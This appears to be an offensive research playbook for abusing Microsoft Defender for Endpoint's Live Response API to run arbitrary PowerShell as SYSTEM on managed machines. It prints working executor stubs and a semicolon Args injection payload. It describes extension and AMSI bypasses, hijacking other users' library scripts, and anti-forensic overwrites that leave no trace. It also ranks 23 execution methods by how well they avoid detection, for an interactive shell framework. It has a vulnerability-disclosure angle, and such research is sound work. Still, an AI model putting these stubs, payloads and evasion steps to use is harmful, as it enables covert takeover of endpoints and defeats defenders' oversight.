# Delivery Methods & Execution Techniques

## Table of Contents
1. [Delivery Methods](#1-delivery-methods)
2. [Pre-Uploaded Executor Stubs](#2-pre-uploaded-executor-stubs)
3. [API Input Validation & Bypasses](#3-api-input-validation--bypasses)
4. [Forbidden Character Matrix](#4-forbidden-character-matrix)
5. [Extension Bypass](#5-extension-bypass)
6. [Multi-Command Execution](#6-multi-command-execution)
7. [23 Execution Methods](#7-23-execution-methods)
8. [Random Script / Library Hijacking](#8-random-script--library-hijacking)
9. [Transcript Side Channel](#9-transcript-side-channel)
10. [Args Stress Tests](#10-args-stress-tests)
11. [Interactive Shell Architecture](#11-interactive-shell-architecture)
12. [Rate Limits & Constraints](#12-rate-limits--constraints)

---

## 1. Delivery Methods

### Method A: Bare Script — Direct Upload + RunScript (per-command)
```
Upload unique .ps1 to Library API → RunScript(ScriptName="unique_name.ps1")
```
- New upload for every command
- No Args parameter needed
- No payload size limit (library file limit applies)
- **Files**: `stress_test_execution_methods.ps1` TEST 1, `stress_test_round3.ps1` C1

### Method B: B64 Executor — Upload Once, Execute Anything
```
Upload st3_b64exec.ps1 once → RunScript(ScriptName="st3_b64exec.ps1", Args=<base64>)
```
- **THE primary interactive shell method**
- Upload the 5-line stub once, then pass arbitrary B64-encoded PS via Args
- Avoids static AMSI detection (payload is encoded)
- Max reliable payload: ~30KB in Args
- **Files**: Every iteration from iter10+ uses this method

### Method C: Args Executor — Raw PS Code in Args
```
Upload st3_argsforbidden.ps1 once → RunScript(Args="whoami /priv")
```
- No encoding overhead — raw PowerShell passed directly
- 13/15 "forbidden" characters actually pass through
- Risk: some special chars may be interpreted by API
- **Files**: `stress_test_round3.ps1` Category B, `iter15e_exec_bypasses.ps1` Phase 3

### Method D: cmd.exe Wrapper — Native Windows Commands
```
Upload st3_cmdwrap.ps1 once → RunScript(Args="dir C:\Windows")
```
- Passes argument to `cmd.exe /c`
- Enables non-PowerShell command execution
- Referenced from jon.glass/blog/Running-Arbitrary-Commands/
- **Files**: `stress_test_execution_methods.ps1` METHOD 6

### Method E: Transcript-Wrapped Execution
```
Upload transcript_wrapped.ps1 → RunScript
```
- Wraps payload in `Start-Transcript` → `Stop-Transcript`
- Captures more detailed output than LR's native transcript
- LR already wraps scripts in its own transcript (jeffreyappel.nl)
- **Files**: `stress_test_execution_methods.ps1` METHOD 2

### Method F: Environment-Sanitized Execution
```
Upload env_sanitize.ps1 → RunScript
```
- Strips non-essential environment variables before payload execution
- Reduces OPSEC footprint from SenseIR's injected env vars
- **Files**: `stress_test_execution_methods.ps1` METHOD 3

### Method G: PutFile + RunScript Chain
```
Single API call: Commands=[PutFile("script.ps1"), RunScript("script.ps1")]
```
- PutFile drops library file to target disk, RunScript executes it
- Both commands in single API call
- API ACCEPTS this chain
- **Files**: `stress_test_round3.ps1` A6, `iter15e_exec_bypasses.ps1` P1_H

### Method H: Multi-Command Batch
```
Single API call: Commands=[RunScript1, RunScript2, ..., RunScript5]
```
- Up to 5 RunScript commands in one API call
- All execute sequentially on target
- **Files**: `iter15e_exec_bypasses.ps1` P1_F, P1_G

### Method I: Semicolon Args Injection — ZERO UPLOAD (Finding 45, CRITICAL CVSS 9.1)
```
RunScript(ScriptName=<ANY_existing_library_script>, Args="; <payload> #")
```
- **No Library upload required** — uses any existing tenant .ps1 as vehicle
- The `;` in Args breaks out of the argument context in the PowerShell wrapper
- Commands after `;` run as separate statements as `NT AUTHORITY\SYSTEM`
- The `#` at the end comments out the wrapper's closing `}"` (prevents parse error)
- **Root cause**: `RunPsScript.dll` uses `CreateProcessA` + native C++ string concat, no PS escaping
- **Zero AMSI**: `AmsiScanBuffer` not imported in `RunPsScript.dll`
- **FullLanguage**: Hardcoded in wrapper, cannot be blocked externally
- **Evidence**: P1_01-P1_08 in `tests/results/msrc_verify_v2_20260323_010753.json`
- **Injection variants**: `;`, `|`, `$()`, `$var` — all confirmed

**Attack pattern:**
```
API Args field: "; whoami; hostname; IEX(B64(arbitrary_payload)) #"
Wrapper becomes: & 'ExistingScript.ps1' ; whoami; hostname; IEX(...) #}"
                                        ^-- ';' breaks out of arg context
                                                                    ^-- '#' neutralizes }"
```

---

## 2. Pre-Uploaded Executor Stubs

### st3_b64exec.ps1 — Universal B64 Executor
```powershell
param([Parameter(Position=0)][string]$EncodedCommand)
if (-not $EncodedCommand -and $args[0]) { $EncodedCommand = $args[0] }
$decoded = [System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($EncodedCommand))
$sb = [ScriptBlock]::Create($decoded)
& $sb
```
- 5 lines. Upload once. Execute ANY PowerShell command by changing Args.
- Uses `ScriptBlock::Create` (not `Invoke-Expression`) for cleaner execution
- Unicode encoding (not UTF8) — matches PowerShell's internal string format
- **Tested in**: Every iteration from iter10 through iter18 (100+ test runs)

### st3_argsforbidden.ps1 — Raw Code Executor + Char Tester
```powershell
param([Parameter(Position=0)][string]$TestInput)
if (-not $TestInput -and $args[0]) { $TestInput = $args[0] }
$bytes = [System.Text.Encoding]::UTF8.GetBytes($TestInput)
$hex = ($bytes | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
Write-Output "RAW_LENGTH: $($TestInput.Length)"
Write-Output "RAW_HEX: $hex"
Write-Output "RAW_VALUE: >>>$TestInput<<<"
try {
    $sb = [ScriptBlock]::Create($TestInput)
    $result = & $sb 2>&1
    foreach ($line in $result) { Write-Output "EXEC_OUT: $line" }
    Write-Output "EXEC_STATUS: SUCCESS"
} catch { Write-Output "EXEC_STATUS: FAILED ($_)" }
```
- Receives raw PS code via Args, hex-dumps it (proof of what arrived), then executes
- Dual purpose: execution AND char filtering validation
- **Tested in**: Round 3 Category B (10 forbidden chars), iter15e Phase 3 (8 stress tests)

### st3_cmdwrap.ps1 — cmd.exe Shell Executor
```powershell
param([Parameter(Position=0)][string]$Command)
if (-not $Command -and $args[0]) { $Command = $args[0] }
C:\windows\system32\cmd.exe /c $Command
```
- Native Windows command execution — no PowerShell needed
- Based on jon.glass technique for running arbitrary commands via LR
- **Tested in**: stress_test_execution_methods METHOD 6, Round 3 C3

### st3_bare.ps1 — Context Probe
- Tests execution context: LanguageMode, LockdownPolicy, Add-Type, P/Invoke, env vars, transcript state
- No Args needed — runs standalone
- Baseline for comparing all other delivery methods

---

## 3. API Input Validation & Bypasses

### Scriptless Execution Attempts (All REJECTED)
| Test ID | Input | API Response | Source |
|---------|-------|-------------|--------|
| A1 | Empty ScriptName `""` | 400 "can't contain empty" | iter10, iter15e |
| A2 | Inline PS `"Write-Output hello"` | 400 (not in library) | iter10 |
| A3 | Relative path `..\..\Windows\...` | **HTTP 500** (server crash) | iter10 |
| A4 | Absolute path `C:\Windows\...` | 400 | iter10 |
| A5 | System script `winrm.cmd` | 400 (not in library) | iter10 |
| A6 | Nonexistent `random_12345.ps1` | 400 | iter10 |
| A7 | Null byte `script.ps1\0.txt` | **HTTP 500** (server crash) | iter10 |
| A8 | URL-encoded `%73%74%33...` | 400 | iter10 |
| A9 | Unicode fullwidth chars | 400 | iter10 |
| A10 | Unknown cmd type `"Execute"` | 400 | iter10 |
| A11 | Args only (no ScriptName) | 400 "ScriptName required" | iter10 |
| A20 | `ScriptContent` param key | 400 | iter10 |

**Key findings**: Path traversal and null byte cause HTTP 500 (server-side crash), not 400.

### Fields That ARE Accepted
| Test | Input | Result |
|------|-------|--------|
| A12 | `$(whoami)` in Comment | ACCEPTED (not evaluated) |
| A13 | PutFile+RunScript chain | ACCEPTED |
| A14 | GetFile command type | ACCEPTED |
| A24 | Triple chain (Put+Run+Get) | ACCEPTED |
| A25 | No Comment field | ACCEPTED (optional) |
| A30 | 10KB Args payload | ACCEPTED |
| A31 | 5x RunScript in one call | ACCEPTED |

---

## 4. Forbidden Character Matrix

Tested via `st3_argsforbidden.ps1` — each char sent as Args, hex-dumped on arrival:

| Char | Symbol | Pass Through | Executes | Notes | Source |
|------|--------|-------------|----------|-------|--------|
| Semicolon | `;` | YES | YES | Multi-statement works | Round3 B1 |
| Pipe | `\|` | YES | YES | Pipeline works | Round3 B2 |
| Ampersand | `&` | **BLOCKED** | — | Only char actually blocked | Round3 B3, SUMMARY_MATRIX |
| Dollar | `$` | YES | YES | Variables resolve | Round3 B4 |
| Exclamation | `!` | YES | YES | Passes through | Round3 B5 |
| Combined `;` + `\|` | `;` `\|` | YES | YES | — | Round3 B6 |
| Backtick | `` ` `` | YES | YES | Escape sequences work | Round3 B7, iter15e P3_F |
| Parentheses | `()` | YES | YES | Subexpressions work | Round3 B8 |
| Braces | `@{}` | YES | YES | Hashtables work | Round3 B9 |
| Redirect | `>` | YES | YES | Output redirection | Round3 B10 |
| ForEach block | `@()..ForEach{$_}` | **BLOCKED** | — | Second blocked pattern | SUMMARY_MATRIX |

**Result**: 13/15 documented "forbidden" characters pass through. API docs are incorrect.

---

## 5. Extension Bypass

Files uploaded to Library API with non-.ps1 extensions still execute as PowerShell:

| Extension | Upload | RunScript | Execution | Source |
|-----------|--------|-----------|-----------|--------|
| `.ps1` | OK | OK | PowerShell | All iterations |
| `.py` | OK | OK | **Executes as PS1** | iter15e P1_C |
| `.txt` | OK | OK | **Executes as PS1** | iter15e P1_D |
| `.bat` | OK | — | E_ABORT by SenseIR | iter10, SUMMARY_MATRIX |
| `.cmd` | OK | — | E_ABORT by SenseIR | iter10 |
| `.exe` | OK | 400 | Staging only | iter10 |

**Impact**: Upload a B64 executor as `diagnostic_report.py` or `readme.txt` to avoid .ps1 scrutiny.

---

## 6. Multi-Command Execution

### Dual RunScript (Test 13.01)
```json
{
  "Commands": [
    {"type":"RunScript", "params":[{"key":"ScriptName","value":"st3_argsforbidden.ps1"},{"key":"Args","value":"cmd1"}]},
    {"type":"RunScript", "params":[{"key":"ScriptName","value":"st3_b64exec.ps1"},{"key":"Args","value":"<b64>"}]}
  ]
}
```
Both execute sequentially in single API call. Proven in iter15e and ultimate_stress 13.01.

### 5x RunScript (Test 13.02)
Five RunScript commands in one call — all ACCEPTED and execute.

### PutFile + RunScript Chain (Test 13.03)
PutFile drops library file to target disk, RunScript executes it — both in single API call.

### Triple Chain: PutFile + RunScript + GetFile (Test 13.04)
All three LR command types in one call — ACCEPTED.

### Library Hijack (Test 13.05)
Pick any existing .ps1 in tenant library and execute it with injected Args.

### Extension Bypass .py (Test 13.06)
Upload a B64 executor as `.py` — API accepts and executes as PowerShell.

### Extension Bypass .txt (Test 13.07)
Upload a probe as `.txt` — API accepts and executes as PowerShell.

### Library Overwrite Anti-Forensics (Test 13.08)
Overwrite existing library file (`OverrideIfExists=true`) — SHA changes, zero Advanced Hunting trace.

---

## 7. 23 Execution Methods

All tested via B64 executor (`executor_b64.ps1`). Canonical test IDs reference `tests/ultimate_stress.ps1` Sections 11-12.

### Direct / In-Process Methods (Section 11 — run in same PS process)

| # | Method | Test ID | Marker | Technique | OPSEC |
|---|--------|---------|--------|-----------|-------|
| M1 | Direct Write-Output | 11.01 | `M1_DIRECT` | Native PowerShell `Write-Output` — baseline | Lowest |
| M2 | ScriptBlock::Create + Invoke | 11.02 | `M2_SCRIPTBLOCK` | `[ScriptBlock]::Create($code)` then `& $sb` | Medium — avoids IEX logging |
| M3 | Invoke-Expression (IEX) | 11.03 | `M3_IEX` | `Invoke-Expression $code` — classic eval | Low — logged by ScriptBlock logging |
| M4 | Add-Type C# in-memory | 11.04 | `M4_ADDTYPE` | `Add-Type -TypeDefinition $csharp` — compiles + invokes C# | High — runs as .NET, not PS |
| M5 | File write + dot-source | 11.05 | `M5_FILE_DOTSOURCE` | Write PS to temp file, `. $file` to execute | Low — file on disk |
| M6 | Dot-source inline ScriptBlock | 11.06 | `M6_DOTSOURCE_INLINE` | `. ([ScriptBlock]::Create($code))` — no file | Medium — same process |
| M7 | P/Invoke kernel32 | 11.07 | `M7_PINVOKE` | `Add-Type` with `[DllImport("kernel32")]` — calls `GetCurrentProcessId` | High — native API |
| M8 | P/Invoke ntdll | 11.08 | `M8_NTDLL` | `Add-Type` with `[DllImport("ntdll")]` — calls `NtQueryInformationProcess` | High — deep native API |
| M9 | CSharpCodeProvider | 11.09 | `M9_CSHARP` | `CSharpCodeProvider.CompileAssemblyFromSource` — runtime compilation | High — separate compiler |
| M10 | DynamicMethod IL emit | 11.10 | `M10_IL` | `System.Reflection.Emit.DynamicMethod` — raw IL bytecode | Highest — no source code |
| M11 | Environment variable IEX | 11.11 | `M11_ENV` | `[Environment]::SetEnvironmentVariable` then `IEX $env:VAR` | Medium — indirect execution |
| M12 | Runspace / PowerShell API | 11.12 | `M12_RUNSPACE` | `[PowerShell]::Create()` in new `RunspaceFactory` runspace | High — isolated execution |

### Indirect / Process Spawn Methods (Section 12 — new process, breaks forensic chain)

| # | Method | Test ID | Marker | Technique | OPSEC |
|---|--------|---------|--------|-----------|-------|
| M13 | cmd.exe /c | 12.01 | `M13_CMD` | `& cmd.exe /c "echo ..."` — native Windows shell | Medium — new cmd.exe child |
| M14 | Nested powershell.exe | 12.02 | `M14_NESTED` | `& powershell.exe -NoP -C $code` — child PS process | Low — visible PS spawn |
| M15 | EncodedCommand | 12.03 | `M15_ENCODED` | `powershell.exe -EncodedCommand $b64` — B64 payload | Medium — encoded but PS spawn |
| M16 | Process::Start | 12.04 | `M16_PROC` | `[Diagnostics.Process]::Start($psi)` with redirected output | Medium — .NET process API |
| M17 | WMI Win32_Process.Create | 12.05 | `M17_WMI` | `([wmiclass]"Win32_Process").Create($cmd)` — WMI provider | High — indirect, different parent |
| M18 | Start-Process | 12.06 | `M18_START` | `Start-Process cmd.exe -ArgumentList "/c ..."` — cmdlet | Medium — standard cmdlet |
| M19 | WScript.Shell COM | 12.07 | `M19_WSCRIPT` | `(New-Object -COM WScript.Shell).Run($cmd)` — COM object | High — COM-based spawn |
| M20 | CIM Win32_Process.Create | 12.08 | `M20_CIM` | `Invoke-CimMethod -ClassName Win32_Process -MethodName Create` | High — CIM provider |
| M21 | Background Job (Start-Job) | 12.09 | `M21_JOB` | `Start-Job -ScriptBlock { ... } \| Wait-Job \| Receive-Job` | Medium — separate runspace |
| M22 | mshta.exe | 12.10 | `M22_MSHTA` | `mshta.exe "javascript:..."` — HTML Application host | High — LOLBin |
| M23 | ThreadPool QueueUserWorkItem | 12.11 | `M23_THREADPOOL` | `[Threading.ThreadPool]::QueueUserWorkItem($callback)` | High — async thread |

### Method Summary

**12 direct** + **11 indirect** = **23 total execution methods**, all confirmed runnable under Live Response's `NT AUTHORITY\SYSTEM` context with `FullLanguage` mode. None are blocked by AMSI (F55), CLM (F50/F56), or ExecutionPolicy (F53).

Key observations:
- All 23 methods run without restriction — no sandbox enforcement
- Process-spawn methods (M13-M23) break the `SenseIR.exe → powershell.exe` parent chain
- WMI/CIM methods (M17, M20) create processes under `wmiprvse.exe` — different parent tree
- IL emit (M10) executes raw bytecode with no PowerShell source on disk or in memory
- Runspace (M12) creates an isolated execution context invisible to the outer session's transcript

---

## 8. Random Script / Library Hijacking

From `iter15e_exec_bypasses.ps1` test P1_E:

```powershell
# List all library files in tenant
$libFiles = Invoke-RestMethod -Uri ".../api/libraryfiles" -Headers $headers
# Pick ANY .ps1 script already uploaded by anyone in the tenant
$randomScriptName = $libFiles.value[0].fileName
# Execute it — if it accepts Args, inject code through it
RunScript(ScriptName=$randomScriptName, Args='Write-Output "HIJACKED:$(whoami)"')
```

**Result**: SUCCEEDED — any script in the tenant library can be executed by any authorized API user.

### Library Anti-Forensics
| Operation | API | Result | AH Trace |
|-----------|-----|--------|----------|
| Overwrite existing file | `OverrideIfExists=true` | SHA changes, HTTP 200 | **ZERO** |
| Delete library file | `DELETE /api/libraryfiles/{name}` | HTTP 204 | **ZERO** |

---

## 9. Transcript Side Channel

From `st3_transcript.ps1` and `stress_test_execution_methods.ps1` METHOD 10:

- LR wraps every script in `Start-Transcript` → `PSScript_Transcript_{GUID}.txt`
- Previous session transcripts are **readable** from new sessions
- Files persist in `PSScriptOutputs/` for **2+ years** (proven)
- Canary files written to `Downloads/` also persist across sessions
- **Cross-operator data leak**: Operator A's transcript readable by Operator B

---

## 10. Args Stress Tests

From `iter15e_exec_bypasses.ps1` Phase 3:

| Test | Args Content | Result |
|------|-------------|--------|
| P3_A | Multi-statement with `;` | SUCCESS — `$a=1; $b=2; $c=$a+$b` executes |
| P3_B | Pipeline with `\|` | SUCCESS — `Get-Process \| Select ...` works |
| P3_C | Nested ScriptBlock in Args | SUCCESS — `[SB]::Create('whoami')` in Args |
| P3_D | IEX in Args | SUCCESS — `IEX 'Write-Output ...'` |
| P3_E | Hashtable `@{}` in Args | SUCCESS — complex data structures |
| P3_F | Backtick escapes | SUCCESS — `` `n `t `` work |
| P3_G | Special variables `$?`, `$PID` | SUCCESS — all resolve |
| P3_H | ForEach alias `%` | SUCCESS — `'a','b' \| % { ... }` |

### Args Size Limits
| Size | Result | Source |
|------|--------|--------|
| 10KB | SUCCESS | iter10 A30 |
| 30KB | SUCCESS (reliable) | SUMMARY_MATRIX |
| 35KB | TIMEOUT (unreliable) | SUMMARY_MATRIX |
| 40KB+ | HTTP 400 (rejected) | SUMMARY_MATRIX |

---

## 11. Interactive Shell Architecture

### Architecture Comparison

| Architecture | Stub Upload | Per-Command Upload | Payload in | Max Size | OPSEC |
|-------------|-------------|-------------------|------------|----------|-------|
| Traditional LR | N/A | Yes (every cmd) | Script body | Unlimited | Low (many uploads) |
| B64 Executor | Once | No | Args (B64) | ~30KB | High (single stub) |
| Args Executor | Once | No | Args (raw) | ~30KB | Medium (visible code) |
| cmd.exe Wrapper | Once | No | Args (cmd) | ~30KB | Medium |
| Multi-Cmd Batch | Once | No | Multiple Args | 5 cmds × 30KB | High |

### Execution Context (Verified on All Machines)
```
Process:  powershell.exe (PID varies)
Parent:   SenseIR.exe
Grand:    MsSense.exe
Great:    services.exe
User:     NT AUTHORITY\SYSTEM
Lang:     FullLanguage
Privs:    28+ including SeDebugPrivilege
Add-Type: Available (in-memory C# compilation)
P/Invoke: Available (kernel32, ntdll, etc.)
```

---

## 12. Rate Limits & Constraints

| Resource | Limit | Handling |
|----------|-------|---------|
| LR Commands | 10/minute | ~6s between commands |
| Library uploads | 50/hour | Auto-wait in framework |
| Library API calls | 100/minute | Separate category |
| General GET | 50/minute | Separate category |
| LR Sessions | 1/machine | Wait or cancel existing |
| Action timeout | 30 min default | Custom via polling |
| Args max size | ~30KB reliable | B64 encoding overhead |
| Commands per call | 5 tested | May accept more |

### Error Handling (Stress-Tested)
| Error | Solution | Source |
|-------|----------|--------|
| `ActiveRequestAlreadyExists` (400) | Cancel blocking action + exponential retry | All harnesses |
| Rate limit (429) | Exponential backoff × 15s | iter15+ |
| Token expired (401) | Auto-refresh via `Ensure-Token` | iter15+ |
| Script not in library | Upload + `Wait-LibraryPropagation` | LaraC2-Beta Api.ps1 |
| Action timeout | Cancel + retry with fresh session | iter15d |
